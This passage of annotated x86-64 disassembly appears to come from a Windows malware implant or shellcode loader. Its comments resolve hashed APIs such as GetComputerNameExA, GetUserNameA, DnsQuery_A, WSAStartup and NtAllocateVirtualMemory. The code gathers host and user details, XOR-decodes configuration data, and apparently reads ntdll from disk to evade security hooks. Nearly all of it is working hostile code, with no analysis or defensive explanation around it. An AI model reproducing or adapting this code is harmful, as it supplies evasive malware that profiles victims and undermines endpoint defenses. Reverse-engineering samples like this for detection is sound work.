    mov rdx, rcx
.L2b4d:
    call .L200
.L2b52:
    jmp .L2784
.L2b57:
    mov r8, qword ptr [rsp + 0x208]
.L2b5f:
    mov edx, 0xe1d4e82b   /* API hash 0xe1d4e82b -> GetComputerNameExA */
.L2b64:
    mov rcx, r12
.L2b67:
    call .Lfc0
.L2b6c:
    xor ecx, ecx
.L2b6e:
    mov edx, 0x104
.L2b73:
    mov qword ptr [rsp + 0x2a0], rax
.L2b7b:
    call .L1d50
.L2b80:
    mov dword ptr [rsp + 0x60], 0x104
.L2b88:
    xor ecx, ecx
.L2b8a:
    cmp dword ptr [rbx + 8], 1
.L2b8e:
    sete cl
.L2b91:
    mov qword ptr [rsp + 0x4c0], rax
.L2b99:
    mov rdx, rax
.L2b9c:
    lea r8, [rsp + 0x60]
.L2ba1:
    add ecx, 1
.L2ba4:
    call qword ptr [rsp + 0x2a0]
.L2bab:
    mov rcx, qword ptr [rsp + 0x4c0]
.L2bb3:
    jmp .L2725
.L2bb8:
    xor r8d, r8d
.L2bbb:
    lea rdx, [rsp + 0x60]
.L2bc0:
    mov rcx, r12
.L2bc3:
    mov byte ptr [rsp + 0x68], 0
.L2bc8:
    movabs rax, 0x3233697061766461   /* literal "advapi32" */
.L2bd2:
    mov qword ptr [rsp + 0x60], rax
.L2bd7:
    call .Le50
.L2bdc:
    mov qword ptr [rsp + 0x218], rax
.L2be4:
    mov r8, rax
.L2be7:
    test rax, rax
.L2bea:
    je .L271d
.L2bf0:
    mov rcx, r12
.L2bf3:
    mov edx, 0x81b69007   /* API hash 0x81b69007 -> GetUserNameA */
.L2bf8:
    call .Lfc0
.L2bfd:
    xor ecx, ecx
.L2bff:
    mov edx, 0x104
.L2c04:
    mov qword ptr [rsp + 0x230], rax
.L2c0c:
    call .L1d50
.L2c11:
    mov dword ptr [rsp + 0x38], 0x104
.L2c19:
    lea rdx, [rsp + 0x38]
.L2c1e:
    mov qword ptr [rsp + 0x4c0], rax
.L2c26:
    mov rcx, rax
.L2c29:
    call qword ptr [rsp + 0x230]
.L2c30:
    jmp .L271d
.L2c35:
    xor r8d, r8d
.L2c38:
    mov eax, 0x6970
.L2c3d:
    lea rdx, [rsp + 0x60]
.L2c42:
    mov rcx, r12
.L2c45:
    mov dword ptr [rsp + 0x60], 0x61736e64   /* literal "dnsa" */
.L2c4d:
    mov word ptr [rsp + 0x64], ax
.L2c52:
    mov byte ptr [rsp + 0x66], 0
.L2c57:
    call .Le50
.L2c5c:
    mov edx, 0xf9ca48e2   /* API hash 0xf9ca48e2 -> DnsQuery_A */
.L2c61:
    mov rcx, r12
.L2c64:
    mov r8, rax
.L2c67:
    mov qword ptr [rsp + 0x228], rax
.L2c6f:
    call .Lfc0
.L2c74:
    mov r8, qword ptr [rsp + 0x228]
.L2c7c:
    mov edx, 0x1d49c73a   /* API hash 0x1d49c73a -> DnsFree */
.L2c81:
    mov rcx, r12
.L2c84:
    mov qword ptr [rsp + 0x258], rax
.L2c8c:
    call .Lfc0
.L2c91:
    cmp dword ptr [rbx + 8], 6
.L2c95:
    mov r8, qword ptr [rbx + 0x10]
.L2c99:
    mov rcx, r12
.L2c9c:
    mov qword ptr [rsp + 0x260], rax
.L2ca4:
    mov edx, 5
.L2ca9:
    mov eax, 0x10
.L2cae:
    cmove edx, eax
.L2cb1:
    call .Lee0
.L2cb6:
    mov qword ptr [rsp + 0x4c0], rax
.L2cbe:
    mov rcx, rax
.L2cc1:
    jmp .L2725
.L2cc6:
    mov edx, 0x3233
.L2ccb:
    xor r8d, r8d
.L2cce:
    mov rcx, r12
.L2cd1:
    mov byte ptr [rsp + 0x3e], 0
.L2cd6:
    mov word ptr [rsp + 0x3c], dx
.L2cdb:
    lea rdx, [rsp + 0x38]
.L2ce0:
    mov dword ptr [rsp + 0x38], 0x5f327377   /* literal "ws2_" */
.L2ce8:
    call .Le50
.L2ced:
    mov edx, 0x5470cdbf   /* API hash 0x5470cdbf -> WSAStartup */
.L2cf2:
    mov rcx, r12
.L2cf5:
    mov r8, rax
.L2cf8:
    mov qword ptr [rsp + 0x220], rax
.L2d00:
    call .Lfc0
.L2d05:
    mov r8, qword ptr [rsp + 0x220]
.L2d0d:
    mov edx, 0x2d595d7c   /* API hash 0x2d595d7c -> WSACleanup; literal "|]Y-" */
.L2d12:
    mov rcx, r12
.L2d15:
    mov qword ptr [rsp + 0x238], rax
.L2d1d:
    call .Lfc0
.L2d22:
    mov r8, qword ptr [rsp + 0x220]
.L2d2a:
    mov edx, 0x33aefb42   /* API hash 0x33aefb42 -> gethostbyname */
.L2d2f:
    mov rcx, r12
.L2d32:
    mov qword ptr [rsp + 0x240], rax
.L2d3a:
    call .Lfc0
.L2d3f:
    mov r8, qword ptr [rsp + 0x220]
.L2d47:
    mov edx, 0xc8fb9a2c   /* API hash 0xc8fb9a2c -> inet_ntoa */
.L2d4c:
    mov rcx, r12
.L2d4f:
    mov qword ptr [rsp + 0x248], rax
.L2d57:
    call .Lfc0
.L2d5c:
    lea rdx, [rsp + 0x60]
.L2d61:
    mov ecx, 0x202
.L2d66:
    mov qword ptr [rsp + 0x250], rax
.L2d6e:
    call qword ptr [rsp + 0x238]
.L2d75:
    test eax, eax
.L2d77:
    jne short .L2dbc
.L2d79:
    mov rcx, qword ptr [rbx + 0x10]
.L2d7d:
    call qword ptr [rsp + 0x248]
.L2d84:
    test rax, rax
.L2d87:
    je short .L2dbc
.L2d89:
    mov rax, qword ptr [rax + 0x18]
.L2d8d:
    mov rax, qword ptr [rax]
.L2d90:
    test rax, rax
.L2d93:
    je short .L2dbc
.L2d95:
    mov ecx, dword ptr [rax]
.L2d97:
    call qword ptr [rsp + 0x250]
.L2d9e:
    mov rcx, rax
.L2da1:
    mov r13, rax
.L2da4:
    call .L3020
.L2da9:
    mov rcx, r13
.L2dac:
    mov rdx, rax
.L2daf:
    call .L1d50
.L2db4:
    mov qword ptr [rsp + 0x4c0], rax
.L2dbc:
    call qword ptr [rsp + 0x240]
.L2dc3:
    mov rcx, qword ptr [rsp + 0x4c0]
.L2dcb:
    jmp .L2725
.L2dd0:
    push r13
.L2dd2:
    mov r13, r9
.L2dd5:
    push r12
.L2dd7:
    push rbp
.L2dd8:
    mov rbp, r8
.L2ddb:
    push rdi
.L2ddc:
    push rsi
.L2ddd:
    push rbx
.L2dde:
    mov rbx, rdx
.L2de1:
    sub rsp, 0x58
.L2de5:
    mov r12, qword ptr [rsp + 0xb0]
.L2ded:
    mov rdi, qword ptr [rsp + 0xb8]
.L2df5:
    mov eax, dword ptr [r12 + 0x308]
.L2dfd:
    test eax, eax
.L2dff:
    jne short .L2e20
.L2e01:
    cmp qword ptr [rbx], 0
.L2e05:
    je .L2ec0
.L2e0b:
    add rsp, 0x58
.L2e0f:
    pop rbx
.L2e10:
    pop rsi
.L2e11:
    pop rdi
.L2e12:
    pop rbp
.L2e13:
    pop r12
.L2e15:
    pop r13
.L2e17:
    ret
.L2e18:
    .byte 0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop dword ptr [rax + rax] */
.L2e20:
    mov rdx, qword ptr [r12 + 0x310]
.L2e28:
    mov rsi, rcx
.L2e2b:
    mov r8d, 1
.L2e31:
    mov rcx, r12
.L2e34:
    call .Le50
.L2e39:
    mov qword ptr [rsi], rax
.L2e3c:
    mov rdx, rax
.L2e3f:
    movsxd rax, dword ptr [rax + 0x3c]
.L2e43:
    add rax, rdx
.L2e46:
    mov ecx, dword ptr [rax + 0x50]
.L2e49:
    mov r10d, dword ptr [rax + 0x2c]
.L2e4d:
    mov eax, dword ptr [rax + 0x1c]
.L2e50:
    mov qword ptr [rdi + 0x68], r10
.L2e54:
    mov rdx, rcx
.L2e57:
    mov qword ptr [rdi + 0x60], rax
.L2e5b:
    mov qword ptr [rdi + 0x58], rcx
.L2e5f:
    mov qword ptr [rsp + 0x48], rcx
.L2e64:
    mov rcx, qword ptr [rsi]
.L2e67:
    call .L1d50
.L2e6c:
    mov qword ptr [rdi + 0x50], rax
.L2e70:
    mov rax, qword ptr [rsi]
.L2e73:
    test rax, rax
.L2e76:
    je short .L2e01
.L2e78:
    mov qword ptr [rdi + 0x48], rax
.L2e7c:
    lea rax, [rsp + 0x44]
.L2e81:
    mov r8, rsi
.L2e84:
    mov rcx, r12
.L2e87:
    mov qword ptr [rsp + 0x28], rax
.L2e8c:
    lea r9, [rsp + 0x48]
.L2e91:
    mov rdx, 0xffffffffffffffff
.L2e98:
    mov dword ptr [rsp + 0x20], 4
.L2ea0:
    mov dword ptr [rsp + 0x44], 0
.L2ea8:
    call .L3a10
.L2ead:
    test eax, eax
.L2eaf:
    jne short .L2ec0
.L2eb1:
    mov rax, qword ptr [rsi]
.L2eb4:
    mov qword ptr [rbx], rax
.L2eb7:
    test rax, rax
.L2eba:
    jne .L2e0b
.L2ec0:
    mov r8, qword ptr [r12]
.L2ec4:
    mov edx, 0xdf411511   /* API hash 0xdf411511 -> NtAllocateVirtualMemory */
.L2ec9:
    mov rcx, r12
.L2ecc:
    call .Lfc0
.L2ed1:
    xor edx, edx
.L2ed3:
    mov r8d, 1
.L2ed9:
    mov qword ptr [r12 + 0x160], rax
.L2ee1:
    mov rcx, rax
.L2ee4:
    call .L1870
.L2ee9:
    mov rcx, qword ptr [r12 + 0x160]
.L2ef1:
    mov word ptr [r12 + 0x168], ax
.L2efa:
    call .L14a0
.L2eff:
    xor r9d, r9d
.L2f02:
    mov r8, rbp
.L2f05:
    mov rcx, r12
.L2f08:
    mov qword ptr [r12 + 0x170], rax
.L2f10:
    mov rdx, 0xffffffffffffffff
.L2f17:
    mov dword ptr [rsp + 0x30], 4
.L2f1f:
    mov dword ptr [rsp + 0x28], 0x3000
.L2f27:
    mov qword ptr [rsp + 0x20], r13
.L2f2c:
    call .L35e0
.L2f31:
    test eax, eax
.L2f33:
    jne .L2e0b
.L2f39:
    mov rax, qword ptr [rbp]
.L2f3d:
    mov qword ptr [rbx], rax
.L2f40:
    add rsp, 0x58
.L2f44:
    pop rbx
.L2f45:
    pop rsi
.L2f46:
    pop rdi
.L2f47:
    pop rbp
.L2f48:
    pop r12
.L2f4a:
    pop r13
.L2f4c:
    ret
.L2f4d:
    nop
.L2f4e:
    nop
.L2f4f:
    nop
.L2f50:
    xor r8d, r8d
.L2f53:
    test rcx, rcx
.L2f56:
    je short .L2f94
.L2f58:
    movzx edx, byte ptr [rcx]
.L2f5b:
    lea r9, [rcx + 1]
.L2f5f:
    test dl, dl
.L2f61:
    je short .L2f94
.L2f63:
    .byte 0x0f,0x1f,0x44,0x00,0x00   /* nop dword ptr [rax + rax] */
.L2f68:
    mov ecx, edx
.L2f6a:
    mov eax, edx
.L2f6c:
    sar dl, 3
.L2f6f:
    add r9, 1
.L2f73:
    sar al, 6
.L2f76:
    and ecx, 0xf
.L2f79:
    and edx, 8
.L2f7c:
    shl r8, 4
.L2f80:
    add eax, ecx
.L2f82:
    or edx, eax
.L2f84:
    movsx rax, dl
.L2f88:
    movzx edx, byte ptr [r9 - 1]
.L2f8d:
    or r8, rax
.L2f90:
    test dl, dl
.L2f92:
    jne short .L2f68
.L2f94:
    mov rax, r8
.L2f97:
    ret
.L2f98:
    nop
.L2f99:
    nop
.L2f9a:
    nop
.L2f9b:
    nop
.L2f9c:
    nop
.L2f9d:
    nop
.L2f9e:
    nop
.L2f9f:
    nop
.L2fa0:
    test rcx, rcx
.L2fa3:
    je short .L2fd0
.L2fa5:
    test rdx, rdx
.L2fa8:
    je short .L2fd0
.L2faa:
    xor r9d, r9d
.L2fad:
    test r8, r8
.L2fb0:
    je short .L2fca
.L2fb2:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.L2fb8:
    movzx eax, byte ptr [rdx + r9]
.L2fbd:
    mov byte ptr [rcx + r9], al
.L2fc1:
    add r9, 1
.L2fc5:
    cmp r8, r9
.L2fc8:
    jne short .L2fb8
.L2fca:
    mov rax, rcx
.L2fcd:
    ret
.L2fce:
    .byte 0x66,0x90   /* nop */
.L2fd0:
    xor eax, eax
.L2fd2:
    ret
.L2fd3:
    nop
.L2fd4:
    nop
.L2fd5:
    nop
.L2fd6:
    nop
.L2fd7:
    nop
.L2fd8:
    nop
.L2fd9:
    nop
.L2fda:
    nop
.L2fdb:
    nop
.L2fdc:
    nop
.L2fdd:
    nop
.L2fde:
    nop
.L2fdf:
    nop
.L2fe0:
    test rcx, rcx
.L2fe3:
    je short .L3010
.L2fe5:
    test rdx, rdx
.L2fe8:
    je short .L3010
.L2fea:
    xor eax, eax
.L2fec:
    jmp short .L2ff9
.L2fee:
    .byte 0x66,0x90   /* nop */
.L2ff0:
    add rax, 1
.L2ff4:
    cmp r8b, r9b
.L2ff7:
    jne short .L3018
.L2ff9:
    movzx r8d, byte ptr [rcx + rax]
.L2ffe:
    movzx r9d, byte ptr [rdx + rax]
.L3003:
    test r8b, r8b
.L3006:
    jne short .L2ff0
.L3008:
    movzx eax, r9b
.L300c:
    neg eax
.L300e:
    ret
.L300f:
    nop
.L3010:
    xor eax, eax
.L3012:
    ret
.L3013:
    .byte 0x0f,0x1f,0x44,0x00,0x00   /* nop dword ptr [rax + rax] */
.L3018:
    movzx eax, r8b
.L301c:
    sub eax, r9d
.L301f:
    ret
.L3020:
    xor eax, eax
.L3022:
    test rcx, rcx
.L3025:
    je short .L3040
.L3027:
    cmp byte ptr [rcx], 0
.L302a:
    je short .L3048
.L302c:
    .byte 0x0f,0x1f,0x40,0x00   /* nop dword ptr [rax] */
.L3030:
    add rax, 1
.L3034:
    cmp byte ptr [rcx + rax], 0
.L3038:
    jne short .L3030
.L303a:
    ret
.L303b:
    .byte 0x0f,0x1f,0x44,0x00,0x00   /* nop dword ptr [rax + rax] */
.L3040:
    ret
.L3041:
    .byte 0x0f,0x1f,0x80,0x00,0x00,0x00,0x00   /* nop dword ptr [rax] */
.L3048:
    ret
.L3049:
    nop
.L304a:
    nop
.L304b:
    nop
.L304c:
    nop
.L304d:
    nop
.L304e:
    nop
.L304f:
    nop
.L3050:
    test rcx, rcx
.L3053:
    je short .L30a0
.L3055:
    test rdx, rdx
.L3058:
    je short .L30a0
.L305a:
    movzx r9d, byte ptr [rdx]
.L305e:
    mov rax, rcx
.L3061:
    test r9b, r9b
.L3064:
    jne short .L3074
.L3066:
    jmp short .L309f
.L3068:
    .byte 0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop dword ptr [rax + rax] */
.L3070:
    add rcx, 1
.L3074:
    movzx eax, byte ptr [rcx]
.L3077:
    test al, al
.L3079:
    je short .L30a0
.L307b:
    cmp r9b, al
.L307e:
    jne short .L3070
.L3080:
    mov r8d, r9d
.L3083:
    xor eax, eax
.L3085:
    .byte 0x0f,0x1f,0x00   /* nop dword ptr [rax] */
.L3088:
    cmp byte ptr [rcx + rax], r8b
.L308c:
    jne short .L3070
.L308e:
    add rax, 1
.L3092:
    movzx r8d, byte ptr [rdx + rax]
.L3097:
    test r8b, r8b
.L309a:
    jne short .L3088
.L309c:
    mov rax, rcx
.L309f:
    ret
.L30a0:
    xor eax, eax
.L30a2:
    ret
.L30a3:
    nop
.L30a4:
    nop
.L30a5:
    nop
.L30a6:
    nop
.L30a7:
    nop
.L30a8:
    nop
.L30a9:
    nop
.L30aa:
    nop
.L30ab:
    nop
.L30ac:
    nop
.L30ad:
    nop
.L30ae:
    nop
.L30af:
    nop
.L30b0:
    test rcx, rcx
.L30b3:
    je short .L30c0
.L30b5:
    .byte 0xe9,0x16,0x00,0x00,0x00   /* jmp 0x30d0 */
.L30ba:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.L30c0:
    xor eax, eax
.L30c2:
    ret
.L30c3:
    nop
.L30c4:
    nop
.L30c5:
    nop
.L30c6:
    nop
.L30c7:
    nop
.L30c8:
    nop
.L30c9:
    nop
.L30ca:
    nop
.L30cb:
    nop
.L30cc:
    nop
.L30cd:
    nop
.L30ce:
    nop
.L30cf:
    nop
.L30d0:
    cmp word ptr [rcx], 0
.L30d4:
    je short .L311f
.L30d6:
    xor eax, eax
.L30d8:
    jmp short .L3103
.L30da:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.L30e0:
    cmp word ptr [rcx + rax*2 + 4], 0
.L30e6:
    lea r8, [rax + 2]
.L30ea:
    je short .L310f
.L30ec:
    cmp word ptr [rcx + rax*2 + 6], 0
.L30f2:
    lea r8, [rax + 3]
.L30f6:
    je short .L310f
.L30f8:
    add rax, 4
.L30fc:
    cmp word ptr [rcx + rax*2], 0
.L3101:
    je short .L3118
.L3103:
    cmp word ptr [rcx + rax*2 + 2], 0
.L3109:
    lea r8, [rax + 1]
.L310d:
    jne short .L30e0
.L310f:
    mov rax, r8
.L3112:
    ret
.L3113:
    .byte 0x0f,0x1f,0x44,0x00,0x00   /* nop dword ptr [rax + rax] */
.L3118:
    mov r8, rax
.L311b:
    mov rax, r8
.L311e:
    ret
.L311f:
    xor r8d, r8d
.L3122:
    jmp short .L310f
.L3124:
    nop
.L3125:
    nop
.L3126:
    nop
.L3127:
    nop
.L3128:
    nop
.L3129:
    nop
.L312a:
    nop
.L312b:
    nop
.L312c:
    nop
.L312d:
    nop
.L312e:
    nop
.L312f:
    nop
.L3130:
    push rbp
.L3131:
    mov edx, 0x7718dab0   /* API hash 0x7718dab0 -> NtOpenFile */
.L3136:
    mov rbp, rsp
.L3139:
    push rbx
.L313a:
    mov rbx, rcx
.L313d:
    and rsp, 0xfffffffffffffff0
.L3141:
    sub rsp, 0x40
.L3145:
    mov r8, qword ptr [rcx]
.L3148:
    call .Lfc0
.L314d:
    mov r8d, 1
.L3153:
    xor edx, edx
.L3155:
    mov qword ptr [rbx + 0x190], rax
.L315c:
    mov rcx, rax
.L315f:
    call .L1870
.L3164:
    mov rcx, qword ptr [rbx + 0x190]
.L316b:
    mov word ptr [rbx + 0x198], ax
.L3172:
    call .L14a0
.L3177:
    mov r8, qword ptr [rbx]
.L317a:
    mov edx, 0xedc557cd   /* API hash 0xedc557cd -> NtReadFile */
.L317f:
    mov rcx, rbx
.L3182:
    mov qword ptr [rbx + 0x1a0], rax
.L3189:
    call .Lfc0
.L318e:
    mov r8d, 1
.L3194:
    xor edx, edx
.L3196:
    mov qword ptr [rbx + 0x1a8], rax
.L319d:
    mov rcx, rax
.L31a0:
    call .L1870
.L31a5:
    mov rcx, qword ptr [rbx + 0x1a8]
.L31ac:
    mov word ptr [rbx + 0x1b0], ax
.L31b3:
    call .L14a0
.L31b8:
    mov r8d, 1
.L31be:
    mov edx, 0xcff37e2f   /* module-name hash 0xcff37e2f -> kernelbase.dll */
.L31c3:
    xor ecx, ecx
.L31c5:
    mov qword ptr [rbx + 0x1b8], rax
.L31cc:
    mov qword ptr [rsp + 0x30], 0
.L31d5:
    mov qword ptr [rsp + 0x38], 0
.L31de:
    call .L1180
.L31e3:
    mov rcx, rax
.L31e6:
    mov qword ptr [rsp + 0x38], rax
.L31eb:
    call .L30b0
.L31f0:
    lea r9, [rsp + 0x30]
.L31f5:
    xor r8d, r8d
.L31f8:
    xor edx, edx
.L31fa:
    add eax, eax
.L31fc:
    mov ecx, 1
.L3201:
    mov word ptr [rsp + 0x30], ax
.L3206:
    add eax, 2
.L3209:
    mov word ptr [rsp + 0x32], ax
.L320e:
    lea rax, [rbx + 0x10]
.L3212:
    mov qword ptr [rsp + 0x20], rax
.L3217:
    call qword ptr [rbx + 0xe0]
.L321d:
    mov r8d, 1
.L3223:
    mov edx, 0x56c944ae   /* module-name hash 0x56c944ae -> ntdll.dll */
.L3228:
    xor ecx, ecx
.L322a:
    call .L1180
.L322f:
    mov rdx, qword ptr [rbx]
.L3232:
    mov rcx, rbx
.L3235:
    mov r8, rax
.L3238:
    call .L1910
.L323d:
    movzx r9d, word ptr [rbx + 0x180]
.L3245:
    test r9w, r9w
.L3249:
    jne short .L32b8
.L324b:
    xor r8d, r8d
.L324e:
    xor edx, edx
.L3250:
    mov rcx, 0xffffffffffffffff
.L3257:
    call qword ptr [rbx + 0x178]
.L325d:
    mov r8d, 1
.L3263:
    mov edx, 0xfe6e3d5a   /* module-name hash 0xfe6e3d5a -> kernel32.dll */
.L3268:
    xor ecx, ecx
.L326a:
    call .L1180
.L326f:
    mov rdx, qword ptr [rbx + 8]
.L3273:
    mov rcx, rbx
.L3276:
    mov r8, rax
.L3279:
    call .L1910
.L327e:
    mov rdx, qword ptr [rbx + 0x10]
.L3282:
    mov r8, qword ptr [rsp + 0x38]
.L3287:
    mov rcx, rbx
.L328a:
    call .L1910
.L328f:
    movzx r9d, word ptr [rbx + 0x180]
.L3297:
    test r9w, r9w
.L329b:
    jne short .L32e0
.L329d:
    xor r8d, r8d
.L32a0:
    xor edx, edx
.L32a2:
    mov rcx, 0xffffffffffffffff
.L32a9:
    call qword ptr [rbx + 0x178]
.L32af:
    mov rbx, qword ptr [rbp - 8]
.L32b3:
    leave
.L32b4:
    ret
.L32b5:
    .byte 0x0f,0x1f,0x00   /* nop dword ptr [rax] */
.L32b8:
    mov rax, qword ptr [rbx + 0x188]
.L32bf:
    xor r8d, r8d
.L32c2:
    xor edx, edx
.L32c4:
    mov rcx, 0xffffffffffffffff
.L32cb:
    mov qword ptr [rsp + 0x20], rax
.L32d0:
    call .L41
.L32d5:
    jmp short .L325d
.L32d7:
    .byte 0x66,0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop word ptr [rax + rax] */
.L32e0:
    mov rax, qword ptr [rbx + 0x188]
.L32e7:
    xor r8d, r8d
.L32ea:
    xor edx, edx
.L32ec:
    mov rcx, 0xffffffffffffffff
.L32f3:
    mov qword ptr [rsp + 0x20], rax
.L32f8:
    call .L41
.L32fd:
    mov rbx, qword ptr [rbp - 8]
.L3301:
    leave
.L3302:
    ret
.L3303:
    nop
.L3304:
    nop
.L3305:
    nop
.L3306:
    nop
.L3307:
    nop
.L3308:
    nop
.L3309:
    nop
.L330a:
    nop
.L330b:
    nop
.L330c:
    nop
.L330d:
    nop
.L330e:
    nop
.L330f:
    nop
.L3310:
    push r12
.L3312:
    push rsi
.L3313:
    mov rsi, rcx
.L3316:
    xor ecx, ecx
.L3318:
    push rbx
.L3319:
    mov rbx, rdx
.L331c:
    mov edx, 0x44
.L3321:
    sub rsp, 0x20
.L3325:
    call .L1d50
.L332a:
    mov edx, dword ptr [rbx + 0xc]
.L332d:
    mov r12, rax
.L3330:
    mov rax, qword ptr [rbx]
.L3333:
    mov qword ptr [r12], rax
.L3337:
    mov eax, dword ptr [rbx + 8]
.L333a:
    mov dword ptr [r12 + 0xc], edx
.L333f:
    mov dword ptr [r12 + 8], eax
.L3344:
    test edx, edx
.L3346:
    jne .L34d0
.L334c:
    mov edx, 0x11
.L3351:
    add rbx, rdx
.L3354:
    mov eax, dword ptr [rbx]
.L3356:
    mov edx, dword ptr [rbx + 8]
.L3359:
    mov dword ptr [r12 + 0x18], eax
.L335e:
    mov eax, dword ptr [rbx + 4]
.L3361:
    mov dword ptr [r12 + 0x20], edx
.L3366:
    mov dword ptr [r12 + 0x1c], eax
.L336b:
    test edx, edx
.L336d:
    jne short .L33d0
.L336f:
    mov ecx, 0xd
.L3374:
    add rbx, rcx
.L3377:
    mov edx, dword ptr [rbx]
.L3379:
    mov dword ptr [r12 + 0x2c], edx
.L337e:
    test edx, edx
.L3380:
    jne short .L33f9
.L3382:
    mov ecx, 5
.L3387:
    add rbx, rcx
.L338a:
    mov edx, dword ptr [rbx]
.L338c:
    mov dword ptr [r12 + 0x38], edx
.L3391:
    test edx, edx
.L3393:
    jne .L3462
.L3399:
    movzx edx, byte ptr [rbx + 5]
.L339d:
    mov dword ptr [rsi + 0x308], edx
.L33a3:
    test edx, edx
.L33a5:
    je short .L33bc
.L33a7:
    mov eax, 6
.L33ac:
    lea rcx, [rbx + rax]
.L33b0:
    call .L1d50
.L33b5:
    mov qword ptr [rsi + 0x310], rax
.L33bc:
    add rsp, 0x20
.L33c0:
    mov rax, r12
.L33c3:
    pop rbx
.L33c4:
    pop rsi
.L33c5:
    pop r12
.L33c7:
    ret
.L33c8:
    .byte 0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop dword ptr [rax + rax] */
.L33d0:
    lea rcx, [rbx + 0xc]
.L33d4:
    call .L1d50
.L33d9:
    mov ecx, dword ptr [r12 + 0x20]
.L33de:
    mov qword ptr [r12 + 0x24], rax
.L33e3:
    test ecx, ecx
.L33e5:
    je short .L336f
.L33e7:
    add rcx, 0xc
.L33eb:
    add rbx, rcx
.L33ee:
    mov edx, dword ptr [rbx]
.L33f0:
    mov dword ptr [r12 + 0x2c], edx
.L33f5:
    test edx, edx
.L33f7:
    je short .L3382
.L33f9:
    lea rcx, [rbx + 4]
.L33fd:
    call .L1d50
.L3402:
    mov qword ptr [r12 + 0x30], rax
.L3407:
    mov rdx, rax
.L340a:
    mov eax, dword ptr [r12 + 0x2c]
.L340f:
    test eax, eax
.L3411:
    je short .L342d
.L3413:
    xor ecx, ecx
.L3415:
    .byte 0x0f,0x1f,0x00   /* nop dword ptr [rax] */
.L3418:
    xor byte ptr [rdx + rcx], al
.L341b:
    mov eax, dword ptr [r12 + 0x2c]
.L3420:
    add rcx, 1
.L3424:
    mov rdx, qword ptr [r12 + 0x30]
.L3429:
    cmp eax, ecx
.L342b:
    ja short .L3418
.L342d:
    mov rcx, rsi
.L3430:
    xor r8d, r8d
.L3433:
    call .Le50
.L3438:
    mov ecx, dword ptr [r12 + 0x2c]
.L343d:
    mov qword ptr [rsi + 0x210], rax
.L3444:
    test ecx, ecx
.L3446:
    je .L3382
.L344c:
    add rcx, 4
.L3450:
    add rbx, rcx
.L3453:
    mov edx, dword ptr [rbx]
.L3455:
    mov dword ptr [r12 + 0x38], edx
.L345a:
    test edx, edx
.L345c:
    je .L3399
.L3462:
    lea rcx, [rbx + 4]
.L3466:
    call .L1d50
.L346b:
    mov qword ptr [r12 + 0x3c], rax
.L3470:
    mov rdx, rax
.L3473:
    mov eax, dword ptr [r12 + 0x38]
.L3478:
    test eax, eax
.L347a:
    je short .L3495
.L347c:
    xor ecx, ecx
.L347e:
    .byte 0x66,0x90   /* nop */
.L3480:
    xor byte ptr [rdx + rcx], al
.L3483:
    mov eax, dword ptr [r12 + 0x38]
.L3488:
    add rcx, 1
.L348c:
    mov rdx, qword ptr [r12 + 0x3c]
.L3491:
    cmp eax, ecx
.L3493:
    ja short .L3480
.L3495:
    mov rcx, rsi
.L3498:
    call .Lbd0
.L349d:
    mov eax, dword ptr [r12 + 0x38]
.L34a2:
    test eax, eax
.L34a4:
    je .L3399
.L34aa:
    movzx edx, byte ptr [rbx + rax + 4]
.L34af:
    add rax, 5
.L34b3:
    mov dword ptr [rsi + 0x308], edx
.L34b9:
    test edx, edx
.L34bb:
    jne .L33ac
.L34c1:
    add rsp, 0x20
.L34c5:
    mov rax, r12
.L34c8:
    pop rbx
.L34c9:
    pop rsi
.L34ca:
    pop r12
.L34cc:
    ret
.L34cd:
    .byte 0x0f,0x1f,0x00   /* nop dword ptr [rax] */
.L34d0:
    lea rcx, [rbx + 0x10]
.L34d4:
    call .L1d50
.L34d9:
    mov edx, dword ptr [r12 + 0xc]
.L34de:
    mov qword ptr [r12 + 0x10], rax
.L34e3:
    test edx, edx
.L34e5:
    je .L334c
.L34eb:
    add rdx, 0x10
.L34ef:
    jmp .L3351
.L34f4:
    nop
.L34f5:
    nop
.L34f6:
    nop
.L34f7:
    nop
.L34f8:
    nop
.L34f9:
    nop
.L34fa:
    nop
.L34fb:
    nop
.L34fc:
    nop
.L34fd:
    nop
.L34fe:
    nop
.L34ff:
    nop
.L3500:
    mov r8d, ecx
.L3503:
    movsx ecx, dl
.L3506:
    add ecx, r8d
.L3509:
    mov eax, ecx
.L350b:
    shr eax, 8
.L350e:
    add eax, ecx
.L3510:
    mov ecx, eax
.L3512:
    shl ecx, 7
.L3515:
    xor eax, ecx
.L3517:
    ret
.L3518:
    nop
.L3519:
    nop
.L351a:
    nop
.L351b:
    nop
.L351c:
    nop
.L351d:
    nop
.L351e:
    nop
.L351f:
    nop
.L3520:
    mov r8d, ecx
.L3523:
    movzx ecx, dl
.L3526:
    add ecx, r8d
.L3529:
    mov eax, ecx
.L352b:
    shr eax, 8
.L352e:
    add eax, ecx
.L3530:
    mov ecx, eax
.L3532:
    shl ecx, 7
.L3535:
    xor eax, ecx
.L3537:
    ret
.L3538:
    nop
.L3539:
    nop
.L353a:
    nop
.L353b:
    nop
.L353c:
    nop
.L353d:
    nop
.L353e:
    nop
.L353f:
    nop
.L3540:
    push rbp
.L3541:
    mov rbp, rsp
.L3544:
    push r13
.L3546:
    mov r13, r8
.L3549:
    push r12
.L354b:
    mov r12, rdx
.L354e:
    push rbx
.L354f:
    mov rbx, rcx
.L3552:
    and rsp, 0xfffffffffffffff0
.L3556:
    sub rsp, 0xa0
.L355d:
    mov rax, qword ptr [rcx + 0x130]
.L3564:
    mov qword ptr [rsp + 0x40], rdx
.L3569:
    lea rdx, [rsp + 0x30]
.L356e:
    mov qword ptr [rsp + 0x48], r8
.L3573:
    lea r8, [rsp + 0x2c]
.L3578:
    mov dword ptr [rsp + 0x2c], 0
.L3580:
    mov qword ptr [rsp + 0x30], rax
.L3585:
    mov qword ptr [rsp + 0x38], 2
.L358e:
    call .L1ec0
.L3593:
    mov edx, dword ptr [rsp + 0x2c]
.L3597:
    test edx, edx
.L3599:
    jne short .L35b5
.L359b:
    movzx r8d, word ptr [rbx + 0x138]
.L35a3:
    test r8w, r8w
.L35a7:
    jne short .L35c0
.L35a9:
    mov rdx, r13
.L35ac:
    mov rcx, r12
